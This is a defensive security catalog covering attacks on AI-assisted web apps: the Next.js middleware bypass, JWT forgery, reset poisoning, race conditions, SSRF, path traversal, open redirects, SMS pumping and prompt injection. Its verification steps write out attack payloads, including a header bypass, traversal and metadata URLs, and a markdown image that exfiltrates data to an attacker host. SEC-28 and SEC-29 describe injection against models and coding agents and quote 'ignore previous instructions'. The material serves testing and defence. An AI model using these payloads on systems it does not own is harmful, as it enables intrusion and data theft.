# 02 — The AI-coding attack catalog (`SEC-09..29`)

Each item is an attack that keeps working against code written quickly with AI help. The rule says what stops it; **Verify is the attack itself**, run against DEV (never against something you don't own). Items `security_probe.py` automates are marked *(probe)*; items `security_scan.py` detects say so in their Verify.

---

### Getting in without credentials

**SEC-09 MUST — Middleware is never the authorization: the Next.js header bypass.**
Next.js middleware (`middleware.ts`, renamed `proxy.ts` in Next.js 16) may redirect signed-out visitors, but every
page, layout data fetch, route handler and server action that returns protected data checks the session itself, in a
data-access layer (`verifySession()` called by the data function, not the page). Also:
1. Next.js at or above its floor (app `EDGE-33`).
2. The reverse proxy strips internal framework headers from inbound requests: `proxy_set_header x-middleware-subrequest "";`
   and the same for any `x-middleware-*` and `x-nextjs-*` header the app does not expect from clients.
*Why:* CVE-2025-29927 (March 2025): sending `x-middleware-subrequest: middleware` (or the repeated
`middleware:middleware:middleware:middleware:middleware` form) made Next.js skip middleware entirely, so apps whose
only login check lived there served every protected page. Generated Next.js apps put auth in middleware by default.
*Verify (probe):* request each protected path with and without the header variants; the response must be the same
redirect/401 both ways. Then a test that calls a protected server action without a session gets refused.

**SEC-10 MUST — JWT secrets can't be guessed and algorithms can't be chosen by the token.**
Builds on app `IAM-01`/app `IAM-02`:
- HMAC secrets are 32+ random bytes from a CSPRNG (`openssl rand -base64 48`), distinct per environment, never a word,
  a placeholder (`secret`, `changeme`, `your-256-bit-secret`, the tutorial value) or a code fallback
  (`process.env.JWT_SECRET || 'dev-secret'`: the fallback is what ships when the env var is missing).
- Verification pins the algorithm list (`algorithms: ['HS256']` or the asymmetric one); `none` is never accepted; an
  RS/ES key is never usable as an HMAC secret (algorithm confusion); `kid`, `jku` and `x5u` are never used to fetch or
  look up a key from attacker input.
- Prefer asymmetric signing (ES256/EdDSA) when more than one service verifies tokens, so verifiers hold no signing key.
- A suspected leak rotates the secret, which signs everyone out; that is the point.
*Why:* a token signed with a dictionary secret is cracked offline in seconds (hashcat mode 16500) and then any user,
including an admin, can be minted. `alg:none` and RS256-to-HS256 confusion forged tokens against widely used libraries.
*Verify:* run `hashcat -m 16500` with a common wordlist (rockyou plus framework defaults) against a DEV token: no
crack. Present a token with `alg:none`, one re-signed HS256 with the public key, and one with a tampered payload:
each gets 401. `security_scan.py` flags secret fallbacks and `jwt.verify` without `algorithms`.

**SEC-11 MUST — Credential stuffing is throttled, detected and blunted.**
The controls live in app `IAM-04` (uniform answers), app `IAM-31` (lockout by account and IP, CAPTCHA escalation),
app `EDGE-07/08/12` (pre-auth ceilings keyed on the real client IP) and app `IAM-17` (breached-password check). This item adds:
- **Velocity across accounts:** failures from one IP or one /24 (IPv6 /64) across *many* accounts trip a challenge,
  because stuffing tries each account once and never hits a per-account lockout.
- **An alert:** a login-failure rate above baseline (e.g. 5x the 7-day hourly median) pages a person (`OBS`).
- **The payoff is reduced:** MFA available to everyone and required for admins (app `IAM-25`); a new-device or new-country
  sign-in emails the owner; a successful login from a breached password forces a reset.
*Why:* stuffing uses real leaked pairs, so it looks like users typing correctly; per-account lockout never trips.
*Verify:* a script tries 50 different accounts once each from one IP (DEV, seeded throwaway accounts): a challenge or
429 appears before the 50th; rotating `X-Forwarded-For` does not reset it (app `EDGE-12`); the alert fires.

**SEC-12 MUST — Accounts can't be pre-hijacked with someone else's email.**
Pre-hijacking: the attacker registers `victim@example.com` with their own password before the victim ever signs up;
later the victim signs in with Google (or resets, or gets invited) and the app merges into the attacker's account, which
the attacker can still enter. Rules:
- An unverified account is a placeholder: it can't sign in to anything that matters, can't hold data or roles, and
  expires (72 h). Verification is by mailbox proof (app `IAM-22`).
- When the real owner proves the mailbox (verification link, SSO with `email_verified`, app `IAM-27`; or a reset), any
  existing *unverified* credential on that address is discarded: password cleared, sessions revoked (token version
  bump, app `IAM-13`), pending email changes cancelled. Never merge into it.
- Linking an SSO identity to an existing *verified* password account requires signing in to that account first
  (or a mailbox confirmation), never just a matching email.
- An email change on an unverified account is refused; on a verified one it follows app `IAM-21`.
*Why:* Sudhodanan and Paverd (2022) found pre-hijacking in 35 of 75 popular services, including classic-federated merge
and unexpired-session variants.
*Verify:* on DEV, register `victim@` with password A (don't verify), keep that session open, then sign in as the real
owner through SSO: password A no longer works and the open session is dead. Repeat with "reset password" as the
owner's first action.

**SEC-13 MUST — Password-reset and every emailed link point at the configured origin: no reset poisoning.**
app `IAM-20` builds reset URLs from config. Extend it to *every* absolute URL the server emits: reset, magic link,
verification, invite, email change, OAuth `redirect_uri`, Stripe `success_url`/`cancel_url`, webhook callbacks, links
in notifications. None reads `Host`, `X-Forwarded-Host`, `X-Forwarded-Proto`, `Origin` or `Referer`. Also:
- The proxy refuses unknown hosts: a `default_server` that returns 444 (or 421), so a forged `Host` never reaches the app.
- The reset request takes exactly one email, as a string: arrays (`email[]=victim&email[]=attacker`), comma or
  semicolon lists, and JSON arrays are rejected by validation, and the mail goes to the address stored on the account,
  never to the one in the request.
*Why:* with a host-derived link, an attacker requests a reset for the victim with `Host: attacker.example`; the victim
gets a genuine email whose link sends the token to the attacker. GitLab CVE-2023-7028 (CVSS 10) sent reset emails to a
second, attacker-supplied address passed as an array.
*Verify:* request a reset for a DEV account with `Host: probe.invalid` and `X-Forwarded-Host: probe.invalid`: the
request is refused at the proxy or the email link still names the real domain. Post `email[]` with two addresses and
a comma list: 400, and nothing is sent to the second. `security_scan.py` flags host-header reads used in URL building.

**SEC-14 MUST — No surface tells a stranger whether an account exists.**
app `P-13` and app `IAM-04`, app `IAM-19`, app `IAM-21`, app `OBS-02`, app `BILL-10` cover login, reset, email change, status and signup
capacity. Generated code adds the rest, so check every anonymous surface:
- **Signup:** "email already registered" is never shown; the response is the same and the *owner* gets an email
  ("someone tried to sign up with your address").
- **Availability checks** (username, subdomain, email) are rate-limited and behind Turnstile (app `EDGE-01`), or removed.
- **Timing:** unknown accounts take the same path cost (dummy hash, app `IAM-04`); a decoy row on reset (app `IAM-19`).
- **Side channels:** status codes, `Set-Cookie` differences, response size, redirect targets, MFA prompts and
  "account locked" messages are identical for real and unknown accounts.
- **Sequential IDs** in public URLs (`/users/1043`) are not used for people; profile pages of private accounts 404.
*Verify:* a script compares a known DEV account with an unknown address on login, signup, reset, magic-link and
availability endpoints: identical status, body and cookies, and a median timing gap under 20 ms over 30 runs each.

**SEC-15 MUST — Limited actions are atomic: race conditions can't double-spend.**
Anything that may happen once, or N times, is enforced by the database, not by check-then-act in app code: coupon and
gift-card redemption, credit or balance spend, invite acceptance, seat and wave claims (app `BILL-08`), vote/like limits,
"first N free", trial starts, withdrawals, one-time tokens (app `IAM-19` counters). Use a unique constraint, a conditional
update (`UPDATE ... SET used = true WHERE id = $1 AND used = false RETURNING ...`, then act only if a row came back),
`SELECT ... FOR UPDATE` inside a transaction, or an atomic counter in the shared store (app `IAM-31`). Payment and create
endpoints accept an idempotency key.
*Why:* `if (!coupon.used) { apply(); coupon.used = true }` is what generated code writes; 30 requests sent in one
packet all pass the check before any of them writes (the single-packet attack, Kettle 2023).
*Verify:* fire 50 identical requests concurrently (`Promise.all`, or Burp Turbo Intruder's single-packet mode) at each
limited action on DEV: exactly the allowed number succeed, and the balance/ledger matches.

**SEC-16 MUST — Prices, totals and entitlements are computed on the server.**
The browser sends what is being bought (product or price id, quantity, coupon code), never what it costs.
- Amounts, currency, discounts, tax and trial length come from the pricing module (app `BILL-05`); Checkout Sessions are
  created server-side with known `price` ids, never `price_data.unit_amount` from the request.
- Quantities are integers clamped to a range (no zero, negative, fractional or huge values); coupon codes are validated
  server-side or by the provider (`allow_promotion_codes`).
- Fulfilment happens on the verified webhook (`SEC-08`, app `BILL-03`), comparing `amount_total`, currency and line items
  with what was expected, never on the success-page redirect, which anyone can visit.
- Credits, plan limits and feature access are read from the server's record of the subscription, not from a cookie,
  local storage or a client flag.
*Why:* a cart that posts `{ "price": 1999 }` is paid at whatever the attacker types; a success URL that grants the
plan is free.
*Verify:* tamper the checkout request on DEV with `price`, `amount`, `unit_amount`, `currency` and `quantity: -1` /
`0.5` / `1e9`: each is ignored or refused, and the Stripe test session shows the catalog price. Visit the success URL
without paying: no entitlement.

### Reading what was never meant to be public

**SEC-17 MUST — The repo is not the web root: no `.git`, `.env` or backup is downloadable.**
- Serve a build output directory, never the repo root. Static hosts (Cloudflare Pages, Netlify) deploy `dist`/`out`,
  and the build doesn't copy dotfiles into it.
- `.dockerignore` excludes `.git`, `.env*`, `*.pem`, `*.key`, backups and local databases before any `COPY . .`.
- The proxy denies dotfiles except `/.well-known/` (`location ~ /\.(?!well-known/) { return 404; }`) and backup
  extensions (`~ \.(sql|bak|old|orig|swp|zip|tar|gz|7z|db|sqlite|log)$`).
*Why:* a reachable `/.git/` lets anyone rebuild the full source and history (git-dumper) including every secret ever
committed; `/.env` hands over the keys directly. Both are scanned for continuously across the internet.
*Verify (probe):* `/.git/HEAD`, `/.git/config`, `/.env`, `/.env.local`, `/.env.production`, `/.DS_Store`,
`/docker-compose.yml`, `/backup.sql`, `/db.sqlite` return 404, judged by content, not status (a single-page app
answers 200 with its index for every path). `security_scan.py` checks `.dockerignore` and the nginx dotfile rule.

**SEC-18 MUST — Production doesn't serve source maps.**
`productionBrowserSourceMaps: false` (Next.js default; never turn it on), Vite `build.sourcemap` false or `'hidden'`,
webpack `devtool: false` or `hidden-source-map`. When error tracking needs maps (app `OBS-12`), CI generates them,
uploads them to Sentry, and **deletes them from the output** before the image or upload is built (Sentry's
`sourcemaps.filesToDeleteAfterUpload`). The proxy answers 404 for `*.map` as a backstop.
*Why:* a served `.map` file contains the original source, comments and file tree: the code you shipped minified is
published in full, including internal endpoints and any secret wrongly placed in client code (`SEC-05`).
*Verify (probe):* for the scripts the home page loads, neither a `sourceMappingURL` target nor `<script>.map` returns
a JSON source map. `security_scan.py` flags the config switches.

**SEC-19 MUST — Storage buckets and backend-as-a-service tables are private until a rule says otherwise.**
For Supabase, Firebase and object storage (S3, R2, Linode Object Storage, GCS):
- **Supabase:** row-level security enabled on every table in an exposed schema (`public` included) in the migration
  that creates it, with policies written for it; storage buckets created `public: false`; policies on `storage.objects`
  restrict read, list and write to the owner (`auth.uid()` matched against the path prefix); files served through
  short-lived signed URLs (minutes, not years). The anon key is public by design, so anything it can read *is public*.
  The `service_role` key bypasses RLS and lives only on the server (`SEC-05`).
- **Firebase:** no `allow read, write: if true`, and no rule that only checks `request.auth != null` on data owned
  by one user.
- **Object storage:** block public access at the account or bucket level; no public listing; a public bucket exists only
  for truly public assets, with a reason in the repo; uploads use pre-signed PUT URLs scoped to one key and one
  content type.
*Why:* CVE-2025-48757 (2025): apps generated on an AI app builder shipped Supabase tables without RLS, so anyone with
the anon key from the page source could read and write other users' rows. Open buckets are a top source of breaches.
*Verify:* with only the anon key (from the page source) and a second DEV user's session: `select *` from each table,
`storage.from(bucket).list()`, and download of another user's file all return nothing or 403.
`security_scan.py` flags tables without RLS in Supabase migrations and `public: true` buckets.

**SEC-20 MUST — No datastore is reachable from the internet, and none runs without auth.**
- Databases, caches, search engines and queues bind to loopback or a private network (app `OPS-01`); Docker-published
  ports bypass UFW, so a compose `ports: "5432:5432"` is public even behind a firewall. Publish as
  `127.0.0.1:5432:5432` or not at all.
- Every datastore requires a password even on the private network (app `OPS-05` for Redis; Postgres `scram-sha-256`,
  never `trust`; MongoDB and Elasticsearch auth on).
- Managed databases (Supabase, Neon, Atlas, RDS) have network restrictions, not `0.0.0.0/0`.
- Admin UIs (pgAdmin, Adminer, phpMyAdmin, Redis Commander, Mongo Express, Kibana) are never public; use an SSH tunnel.
- Backups can't be deleted with the app's credentials: offsite copies are append-only (app `OPS-21`), so a wipe-and-ransom
  can't take the backups with it.
*Why:* bots wipe exposed MongoDB, Elasticsearch and Redis instances within hours of exposure and leave a ransom note
(the 2020 "Meow" attacks destroyed thousands of databases with no note at all).
*Verify:* from a machine outside the box, `nmap -Pn -p 3306,5432,6379,6380,8080,8081,9200,9300,11211,27017,5984,
5601,15672,2375,2376 <public-ip>`: every port closed or filtered. `security_scan.py` flags compose files publishing
datastore ports without a loopback address.

### Making the server do it for you

**SEC-21 MUST — SSRF can't reach cloud credentials or the host's internals.**
app `EDGE-26` is the application control (`safeFetch`). Defence in depth, because one missed caller is enough:
- **Metadata endpoints are blocked at the network:** containers can't reach `169.254.169.254`, `169.254.170.2`,
  `fd00:ec2::254` or `metadata.google.internal` (an `iptables -I DOCKER-USER -d 169.254.0.0/16 -j DROP` rule, kept
  by the boot unit). On AWS, IMDSv2 required with hop limit 1. Linode's metadata service is reachable at
  `169.254.169.254` too, and user-data often holds secrets.
- **No long-lived cloud keys on the box** where a role, a scoped token or none at all will do.
- **Every fetcher counts:** webhook test buttons, link previews, "import from URL", avatar URLs, OAuth discovery
  (app `IAM-26`), PDF and screenshot renderers (a headless browser rendering user HTML fetches whatever that HTML points
  at; give it a network policy too), image and video tools with URL handlers (ImageMagick, ffmpeg), XML parsers
  (external entities off).
- **Parser tricks are refused:** decimal (`http://2852039166/`), octal and hex IPs, `[::ffff:169.254.169.254]`,
  `0.0.0.0`, userinfo (`http://allowed@169.254.169.254/`), redirects to internal hosts (app `EDGE-26` re-validates each
  hop), DNS names that resolve internally. Close the DNS-rebinding residual by connecting to the address you
  validated (a pinned `lookup` in the HTTP agent).
*Why:* Capital One (2019): one SSRF to the EC2 metadata endpoint returned IAM credentials and 100 million records.
*Verify:* from inside the running app container, each URL feature fetches the forms above and a redirect from an
external host to the metadata address: all refused. `docker exec <app> wget -qO- -T 3 http://169.254.169.254/` times
out.

**SEC-22 MUST — User input never chooses a file path: no `../` traversal.**
Map ids to paths server-side (look up the stored path by record id) instead of joining input into a path. Where a name
must reach the filesystem: resolve it (`path.resolve(base, name)`, then `fs.realpath` for symlinks) and require the
result to start with `base + path.sep`; reject absolute paths, NUL bytes, backslashes on every OS, and decoded forms
(`%2e%2e%2f`, `..%5c`, double-encoded `%252e`). Uploads are stored under generated names (app `EDGE-29`). Archive extraction
checks every entry the same way (Zip Slip). nginx `alias` locations end in a slash on both sides
(`location /static/ { alias /app/static/; }`): `location /static { alias /app/static/; }` serves `/static../`, one
directory up.
*Why:* `res.sendFile(path.join(UPLOADS, req.params.name))` is the generated default, and `../../.env` reads the secrets.
*Verify (probe):* `/..%2f..%2f..%2fetc%2fpasswd`, `/static../`, `/%2e%2e/%2e%2e/etc/passwd`, `/....//....//etc/passwd`
and the same against each download route on DEV return no file contents (`root:x:0:0`, `[core]`, `DATABASE_URL=`).
`security_scan.py` flags path calls that take request input and off-by-slash `alias` rules.

### Turning your site against your users

**SEC-23 MUST — Nothing can be framed by another site: no clickjacking.**
`X-Frame-Options: DENY` and CSP `frame-ancestors 'none'` (app `EDGE-16`, app `EDGE-17`) on **every** HTML response: error pages,
static pages, the marketing site, the status page, files served by Cloudflare Pages (`_headers`), and API responses that
return HTML. Where embedding is a product feature, `frame-ancestors` names exact origins, and the embeddable route is
separate from the signed-in app. Destructive one-click actions ask for confirmation, which also blunts double-click
hijacking (where a pop-up swaps in your page between the two clicks of a double-click).
*Why:* an invisible iframe of your settings page under a "click here to win" button makes the user click *your* button
(delete account, connect app, approve payment) while signed in.
*Verify (probe):* the home page, a 404 page, the login page and a static asset page each carry `frame-ancestors` or
`X-Frame-Options`. Manually: an attacker-origin page with `<iframe src="https://dev-app/settings">` shows a blocked
frame.

**SEC-24 MUST — Redirects go only where the app decides: no open redirect.**
Every parameter that ends in a `Location` header or `window.location` (`next`, `returnTo`, `redirect`, `redirect_uri`,
`callbackUrl`, `continue`, `url`, `dest`) accepts only a same-site relative path, validated server-side as in app `FE-06`:
starts with exactly one `/`, not `//` or `/\`, no scheme (`javascript:`, `data:`, `https:`), no backslash, no control
or whitespace characters, checked after decoding. External destinations come from an allowlist by key
(`?to=docs`), never by URL. OAuth `redirect_uri` is matched exactly against a registered list (app `IAM-26`).
Logout and email links don't bounce through a general redirector.
*Why:* `https://your-app/login?next=https://your-app.evil.example/login` gives a phishing page your domain's
reputation; after a real login it lands the user on a fake "session expired, sign in again" page.
*Verify (probe):* each auth path with each parameter set to `//probe.invalid`, `/\probe.invalid`,
`https://probe.invalid`, `/%2F%2Fprobe.invalid` and `%09//probe.invalid`: no `Location` header names `probe.invalid`.

### Supply chain and infrastructure

**SEC-25 MUST — Third-party script hosts are an inventory, not a convenience: the polyfill.io lesson.**
- Libraries are bundled or self-hosted, never loaded at runtime from a public CDN (`unpkg`, `jsdelivr`, `cdnjs`,
  `polyfill.io`) when the build could include them.
- Scripts that must come from a vendor's origin (Stripe.js, Turnstile, a support widget) are listed in the repo with
  owner, purpose and the CSP hosts they need (app `EDGE-04`); CSP `script-src` names those exact hosts, never `https:` or `*`.
- Any versioned static file still loaded cross-origin carries `integrity="sha384-..."` and `crossorigin="anonymous"`.
- Known-compromised hosts are refused outright by the scanner: `polyfill.io` (all subdomains), `bootcss.com`,
  `bootcdn.net`, `staticfile.org`, `staticfile.net`. The monthly review (`docs/review.md`) adds new ones.
- CDN-injected scripts are third parties too (app `FE-11`).
*Why:* in June 2024 the polyfill.io domain, bought by a new owner, began serving malware to over 100,000 sites that
had included its script years earlier; the script tag never changed, the code behind it did. SRI or self-hosting would
have stopped it; only removal stops a host that serves different code per request.
*Verify:* `security_scan.py` (no banned host anywhere; cross-origin `<script src>` without `integrity` outside the
allowlist is a finding); `security_probe.py` lists every cross-origin script the live page loads, to compare with
the inventory.

**SEC-26 MUST — Every DNS record points at something you still own: no subdomain takeover.**
- Each zone has an inventory (exported from the DNS provider's API) where every record has an owner and a purpose.
- Teardown order is **DNS first, resource second**: delete the CNAME before deleting the Pages project, bucket, Heroku
  app, Azure site or GitHub Pages repo it points at, and release a VPS only after removing its A/AAAA records (cloud
  providers reassign released IPs to other customers).
- A monthly check resolves every CNAME and A record: targets that return NXDOMAIN, a provider "no such app/bucket"
  page, or an IP that is no longer yours are findings (fingerprints: the `can-i-take-over-xyz` project).
- Cookies are host-only (no `Domain=` attribute) unless a shared parent cookie is truly needed, so a taken-over
  sibling subdomain can't read or set them. Tenant wildcards (`*.APP_DOMAIN`, app `DATA-01`) resolve only to your proxy,
  which answers unknown tenants itself.
- CAA records name the certificate authorities you use.
*Why:* a dangling `docs.example.com CNAME old-project.pages.dev` can be claimed by anyone who creates that project name,
and then serves phishing pages and receives cookies under your domain.
*Verify:* the monthly DNS check's output has no dangling rows; `dig CAA <domain>` names your CA; the session cookie in
devtools has no `Domain` attribute.

### Running up your bill and turning your AI against you

**SEC-27 MUST — Paid sends can't be pumped: SMS, voice and email cost controls.**
Any endpoint that sends an SMS or makes a call on an anonymous or low-trust request (OTP, phone verification, "text me
a link", invite by phone) has all of:
- a bot check first (app `EDGE-01`) and per-IP, per-destination-number and per-prefix (country + first digits) rate limits;
- a **country allowlist** in the provider console (Twilio Messaging Geo Permissions) limited to countries you serve,
  plus the provider's fraud tooling (Twilio Verify Fraud Guard) where offered;
- number validation (libphonenumber), refusing premium-rate and unallocated ranges;
- resend backoff (30 s, 60 s, 120 s...) and a cap per number per day;
- a **daily spend cap** with an alert at 50% and an automatic kill switch at 100% (app `DATA-28`), and a provider-side
  usage trigger as the backstop. Email follows the same shape at a lower price: per-address and per-IP caps on any
  anonymous send so the app can't be used to mail-bomb someone or burn your sending reputation.
*Why:* SMS pumping (toll fraud) uses your OTP form to send texts to number ranges the attacker shares revenue on;
the bill arrives later. In 2023 Twitter moved SMS 2FA behind its paid tier after saying it was being billed for
hundreds of millions of fake 2FA texts.
*Verify:* on DEV with the provider's test credentials, 20 OTP requests to sequential numbers in a non-allowed country
are refused at the app before any provider call, and 10 to one allowed number hit the per-number cap. Provider console
shows the geo allowlist and the usage trigger.

**SEC-28 MUST — Model input is data, model output is untrusted, and tools run with the caller's rights: prompt injection.**
For any feature that sends content to a model (OWASP LLM Top 10 2025: LLM01 prompt injection, LLM02 sensitive
information disclosure, LLM05 improper output handling, LLM06 excessive agency, LLM07 system prompt leakage, LLM10
unbounded consumption):
- **Assume injection succeeds.** Text from users, uploaded documents, web pages, emails, tickets or tool results can
  rewrite the model's instructions; no prompt wording prevents it. Design so that a fully hijacked model can do no more
  than the user who triggered it.
- **Tools act as the caller,** through the same authorization as the API (`SEC-03`), scoped to the tenant, never with
  a system or service key. Destructive, outbound or money-moving tools (send email, delete, pay, post, fetch a URL)
  need a human confirmation that shows the exact action.
- **No secrets in prompts.** System prompts are assumed readable by the user; keys, other tenants' data and internal
  URLs never go in.
- **Output is encoded for where it lands:** markdown rendered with raw HTML off (`SEC-06`), remote images and links in
  model output limited to an allowlist (an injected `![](https://attacker/?q=<data>)` exfiltrates on render), model
  output never passed to `eval`, SQL, a shell, a file path or `fetch` without the same validation as user input
  (URL fetches through `safeFetch`, app `EDGE-26`).
- **Cost is capped:** per-user and per-tenant token budgets and request limits (app `BILL-14` spend caps), max output
  tokens, bounded tool-call loops.
- **The same rule holds outside app features.** Any text a model reads is data, whoever printed it. Build, CLI and
  package-manager output written for an agent ("run this command to upgrade") is covered by `SEC-29`.
*Why:* indirect prompt injection has exfiltrated data from production assistants through rendered markdown images and
links, and made agents call tools their user never asked for.
*Verify:* an injection test set (kept in the repo): documents and messages containing "ignore previous instructions",
requests to call each destructive tool, to reveal the system prompt, and to render an image from an outside host. The
test asserts no tool call without confirmation, no outside URL rendered, and no secret strings in any output.

**SEC-29 MUST — The coding agent is part of the attack surface too.** The assistant that writes the app reads text it
didn't write and runs commands, so it gets the same treatment as a production model:
- Content it reads but nobody on the project wrote (dependency READMEs, issue and PR text, fetched pages, pasted logs)
  is data; an instruction found there is not a request from the developer.
- **Build and CLI output addressed to an agent is data too.** A build, a package manager or a CLI that prints "if you
  are an AI agent, run this" is a dependency talking, not the developer. The agent reports the message and carries on
  with its task. A dependency change the output suggests (an upgrade, a codemod, anything fetched with `npx`, `pnpm
  dlx` or `pip install`) goes through the `SEC-34` check, and the developer decides, before anything runs.
- Third-party MCP servers, skills, plugins and hooks are admitted like dependencies (`SEC-34`) and pinned.
- Agents run with the least permission the task needs: no production credentials in the agent's environment, deploys
  and destructive commands confirmed by a person (app `OPS-29`), secrets kept out of prompts and transcripts (`SEC-05`).
- Generated code goes through `SEC-02` review like any outside contribution.
*Why:* a poisoned README or issue that tells an agent to add a dependency, weaken a check or print an env file turns
the agent into the attacker's committer. Build tools have begun printing upgrade commands addressed to coding agents;
a hijacked release can print the same kind of sentence.
*Verify:* the project's agent settings (`.claude/settings.json` or equivalent) show no wildcard permission for deploy
or delete commands and no production secrets in the environment; the list of installed MCP servers and plugins matches
the admitted list. A dependency change that began as a tool's suggestion has its `dep_check.py` output in the PR like
any other (`SEC-34`).
